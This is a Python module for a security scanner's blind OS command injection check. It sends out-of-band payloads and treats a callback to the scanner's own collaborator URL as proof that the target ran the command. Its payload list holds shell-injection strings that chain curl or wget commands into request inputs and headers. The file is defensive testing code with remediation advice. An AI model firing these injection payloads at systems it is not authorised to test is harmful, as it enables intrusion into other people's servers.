"""Active check: out-of-band OS command injection / blind RCE (CWE-78).

The in-band command-injection check needs the command's output reflected back. Many
real RCEs are *blind* — no output — so this variant proves execution differently:
it injects payloads that make the server fetch a unique collaborator URL
(``;curl <oob>``, ``$(wget <oob>)``, ...). A callback to that URL is proof the shell
ran our command, even with no visible output.

Only ever calls back to our own collaborator; the fetched URL is harmless.
"""

from __future__ import annotations

import asyncio

from oast import Oast
from scanner.inputs import InjectableInput, InputLocation
from scanner.transport import Prober, mutate

from ..cvss import FULL_COMPROMISE
from ..engine import Severity
from .base import ActiveCheck, Finding, finding_for_input

_REMEDIATION = (
    "Never pass user input to a shell. Use exec-style APIs with an argument array, "
    "allow-list expected values, and drop shell metacharacters. Egress-filter the "
    "server so it cannot make arbitrary outbound requests."
)


def _payloads(url: str) -> list[str]:
    return [
        f";curl {url}",
        f"|curl {url}",
        f"`curl {url}`",
        f"$(curl {url})",
        f"& curl {url}",
        f";wget -qO- {url}",
        f"\n curl {url}\n",
    ]


class OobCommandInjectionCheck(ActiveCheck):
    check_id = "command-injection-oob"
    name = "OS Command Injection (out-of-band / blind)"
    cwe = "CWE-78"
    owasp = "A03:2021 Injection"
    severity = Severity.CRITICAL
    cvss = FULL_COMPROMISE

    def __init__(self, oast: Oast, poll_attempts: int = 3, poll_delay: float = 0.25) -> None:
        self._oast = oast
        self._attempts = poll_attempts
        self._delay = poll_delay

    def applies_to(self, inp: InjectableInput) -> bool:
        """Out-of-band command injection accepts query/body, path segments, JSON
        fields, cookies AND headers. It keys on an external DNS/HTTP callback rather
        than an in-band echo, so it works for blind sinks reached from a logged
        header (User-Agent, X-Forwarded-For) as well as from body/path/cookie
        values — the header case the in-band variant deliberately skips."""
        return inp.location in {
            InputLocation.QUERY,
            InputLocation.BODY,
            InputLocation.PATH,
            InputLocation.JSON_POINTER,
            InputLocation.COOKIE,
            InputLocation.HEADER,
        }

    async def run(self, inp: InjectableInput, prober: Prober) -> list[Finding]:
        token, url = self._oast.new_probe()
        for payload in _payloads(url):
            await prober.send(mutate(inp, payload))

        interactions = await self._await_callback(token)
        if not interactions:
            return []

        first = interactions[0]
        return [
            finding_for_input(
                self,
                inp,
                title="Blind OS command injection — server executed an injected command",
                confidence=0.97,
                evidence={
                    "oob_url": url,
                    "interactions": len(interactions),
                    "first_callback": {"method": first.method, "remote_addr": first.remote_addr},
                    "note": "Injected shell command fetched a unique collaborator URL "
                    "(out-of-band proof of command execution).",
                },
                remediation=_REMEDIATION,
                # No in-band transaction, but a callback only the scanner could
                # have triggered is a positive signal — verified by construction.
                verified=True,
                # Deliberately no transaction: this is a blind finding. The proof is
                # the collaborator callback, not any response the target returned,
                # and we sent several payloads without knowing which one fired. A
                # request that may not be the triggering one would mislead a
                # reviewer trying to reproduce it — the callback detail above is the
                # honest evidence.
            )
        ]

    async def _await_callback(self, token: str):  # type: ignore[no-untyped-def]
        for attempt in range(self._attempts):
            hits = self._oast.poll(token)
            if hits:
                return hits
            if attempt < self._attempts - 1:
                await asyncio.sleep(self._delay)
        return self._oast.poll(token)
